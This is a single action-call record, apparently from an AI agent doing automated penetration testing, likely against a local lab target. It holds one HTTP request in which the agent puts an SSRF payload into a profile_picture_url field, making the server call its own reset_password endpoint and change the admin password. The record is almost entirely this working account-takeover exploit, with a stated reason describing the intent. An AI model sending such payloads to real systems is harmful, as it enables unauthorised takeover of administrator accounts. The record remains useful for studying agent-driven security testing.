# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"通过 profile_picture_url SSRF 让服务器本地请求 reset_password 重置 admin 密码","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"email":"t1@example.com","first_name":"T","last_name":"U","profile_picture_url":"http://127.0.0.1:32822/reset_password?username=admin\u0026newpassword=Pwned12345"},"max-body-size":2048,"method":"POST","save-packet":true,"url":"http://127.0.0.1:32822/profile"},"identifier":"ssrf_reset_admin"}
```

